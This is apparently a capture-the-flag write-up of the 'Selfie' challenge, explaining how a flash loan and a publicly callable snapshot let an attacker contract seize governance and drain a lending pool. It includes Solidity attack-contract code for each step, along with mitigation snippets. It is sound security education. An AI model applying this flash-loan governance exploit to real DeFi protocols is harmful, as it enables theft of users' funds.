# Selfie Attack Analysis: Bypassing the Contract Check

## Overview

The Selfie challenge demonstrates a critical vulnerability in DeFi governance systems where flash loans can be used to temporarily gain voting power and execute malicious governance actions. Despite the `flashLoan()` function having a contract check `require(msg.sender.isContract(), "Sender must be a deployed contract")`, the attack still succeeds through careful contract architecture design.

## Vulnerability Summary

The attack exploits the combination of:
1. Flash loan mechanism that temporarily grants massive token holdings
2. Snapshot-based governance that records voting power at specific moments
3. 2-day delay between proposal queuing and execution
4. Misconception that requiring `msg.sender.isContract()` provides meaningful security

## Contract Architecture Analysis

### Key Contracts

**SelfiePool.sol**
- Contains 1.5M DVT tokens
- Provides flash loans with contract check requirement
- Has `drainAllFunds()` function protected by governance modifier
- Uses `nonReentrant` modifier but vulnerable to cross-function reentrancy

**SimpleGovernance.sol**
- Requires >50% of total token supply for proposals (`_hasEnoughVotes`)
- Uses snapshot-based voting power calculation
- 2-day delay between proposal and execution
- Allows arbitrary function calls through governance actions

**DamnValuableTokenSnapshot.sol**
- ERC20 token with snapshot functionality
- Tracks balances at specific snapshot moments
- Critical: `snapshot()` function is public and callable by anyone

## Attack Mechanism Detailed Analysis

### Phase 1: Flash Loan Initiation

```solidity
// Attack Contract calls SelfiePool.flashLoan()
function attack() external {
    pool.flashLoan(TOKENS_IN_POOL); // 1.5M tokens
}
```

**Call Chain Analysis:**
```
EOA (attacker) → Attack Contract → SelfiePool.flashLoan()
                     ↑
               msg.sender context
```

At this point:
- `msg.sender` in `flashLoan()` = Attack Contract address
- `tx.origin` = EOA (attacker)
- **Contract check passes**: Attack Contract is indeed a deployed contract

### Phase 2: Token Transfer and Callback

The `flashLoan()` function:
1. Transfers 1.5M tokens to Attack Contract
2. **Verifies contract check**: `require(msg.sender.isContract())` ✅ PASSES
3. Calls back to Attack Contract: `receiveTokens(address,uint256)`

### Phase 3: Governance Exploitation (receiveTokens callback)

```solidity
function receiveTokens(address tokenAddress, uint256 amount) external {
    // Attack Contract now holds 1.5M DVT tokens

    // Step 1: Trigger snapshot to record current holdings
    DamnValuableTokenSnapshot(tokenAddress).snapshot();

    // Step 2: Queue malicious governance action
    bytes memory data = abi.encodeWithSignature(
        "drainAllFunds(address)",
        msg.sender // Attack Contract address
    );

    governance.queueAction(
        address(pool),    // target: SelfiePool
        data,            // drainAllFunds call
        0               // no ETH transfer
    );

    // Step 3: Return tokens to complete flash loan
    DamnValuableTokenSnapshot(tokenAddress).transfer(address(pool), amount);
}
```

**Critical Insight**: The snapshot captures the Attack Contract holding 1.5M tokens (75% of 2M total supply), granting it governance control.

### Phase 4: Governance Execution (After 2-day delay)

```solidity
function completeAttack(uint256 actionId) external {
    governance.executeAction(actionId);
    // This calls SelfiePool.drainAllFunds(attackContract)
    // Transfers all pool tokens to Attack Contract
}
```

## Why the Contract Check Fails as Security

### Common Misconceptions

**Misconception 1**: "Contract check prevents EOA attacks"
- **Reality**: Attack Contract satisfies the requirement while still being attacker-controlled

**Misconception 2**: "Contracts are more trustworthy than EOAs"
- **Reality**: Anyone can deploy malicious contracts with arbitrary logic

**Misconception 3**: "Contract check provides access control"
- **Reality**: No verification of contract legitimacy, purpose, or behavior

### The Real Problem: msg.sender vs tx.origin Confusion

The contract check only validates that the immediate caller is a contract, but doesn't consider:
- **Contract Origin**: Who deployed the contract?
- **Contract Logic**: What does the contract actually do?
- **Ultimate Beneficiary**: Who controls the contract's actions?

## Attack Flow Diagram

```
1. EOA calls Attack Contract
   ├── Attack Contract calls pool.flashLoan(1.5M)
   │   ├── SelfiePool checks: msg.sender.isContract() ✅
   │   ├── SelfiePool transfers 1.5M DVT to Attack Contract
   │   └── SelfiePool calls Attack Contract.receiveTokens()
   │
2. Inside receiveTokens callback:
   ├── Attack Contract triggers snapshot() (records 1.5M DVT balance)
   ├── Attack Contract calls governance.queueAction()
   │   ├── Governance checks: _hasEnoughVotes() ✅ (75% voting power)
   │   └── Governance queues drainAllFunds action
   └── Attack Contract returns 1.5M DVT to complete flash loan

3. After 2-day delay:
   ├── EOA calls Attack Contract.completeAttack()
   ├── Attack Contract calls governance.executeAction()
   └── Governance executes drainAllFunds() → All funds to Attack Contract
```

## msg.sender Context Analysis

| Call Level | Function | msg.sender | tx.origin |
|------------|----------|------------|-----------|
| 1 | Attack.attack() | Attack Contract | EOA |
| 2 | SelfiePool.flashLoan() | Attack Contract | EOA |
| 3 | Attack.receiveTokens() | SelfiePool | EOA |
| 4 | SimpleGovernance.queueAction() | Attack Contract | EOA |

**Key Security Failure**: At level 2, the contract check validates that `msg.sender` (Attack Contract) is a contract, but this provides no security since the Attack Contract is controlled by the attacker.

## Secure Implementation Recommendations

### 1. Proper Access Control
```solidity
mapping(address => bool) public authorizedContracts;

function flashLoan(uint256 borrowAmount) external nonReentrant {
    require(authorizedContracts[msg.sender], "Unauthorized contract");
    // ... rest of function
}
```

### 2. Governance Anti-Flash Loan Protection
```solidity
function _hasEnoughVotes(address account) private view returns (bool) {
    // Use historical snapshot, not current balance
    require(lastSnapshotId > 0, "No snapshots available");
    uint256 balance = governanceToken.balanceOfAt(account, lastSnapshotId - 1);
    uint256 halfTotalSupply = governanceToken.totalSupplyAtLastSnapshot() / 2;
    return balance > halfTotalSupply;
}
```

### 3. Multi-Block Voting Requirements
```solidity
struct VotingRequirement {
    uint256 minBlocksPrior;
    uint256 minHoldingDuration;
}

function _hasEnoughVotes(address account) private view returns (bool) {
    // Require sustained token holdings across multiple blocks
    for (uint i = 1; i <= REQUIRED_BLOCKS; i++) {
        uint256 pastBalance = governanceToken.balanceOfAt(
            account,
            lastSnapshotId - i
        );
        if (pastBalance <= halfTotalSupply) return false;
    }
    return true;
}
```

### 4. Flash Loan Protection Pattern
```solidity
mapping(address => uint256) private lastFlashLoanBlock;

function flashLoan(uint256 amount) external {
    lastFlashLoanBlock[msg.sender] = block.number;
    // ... flash loan logic
}

modifier noFlashLoan() {
    require(
        lastFlashLoanBlock[msg.sender] < block.number,
        "Flash loan in same block"
    );
    _;
}
```

## Conclusion

The Selfie attack succeeds because the contract check in `flashLoan()` is a superficial security measure that doesn't address the real threat model. The attack demonstrates that:

1. **Contract checks alone don't provide security** - Anyone can deploy malicious contracts
2. **Snapshot governance is vulnerable to flash loans** - Temporary token holdings can be captured
3. **Cross-function reentrancy exists** - Flash loan enables governance manipulation before repayment
4. **msg.sender vs tx.origin distinction is critical** - Contract callers can still be attacker-controlled

The fundamental issue is treating all contracts equally without considering their legitimacy, purpose, or control structure. True security requires understanding the threat model and implementing appropriate access controls rather than relying on superficial checks.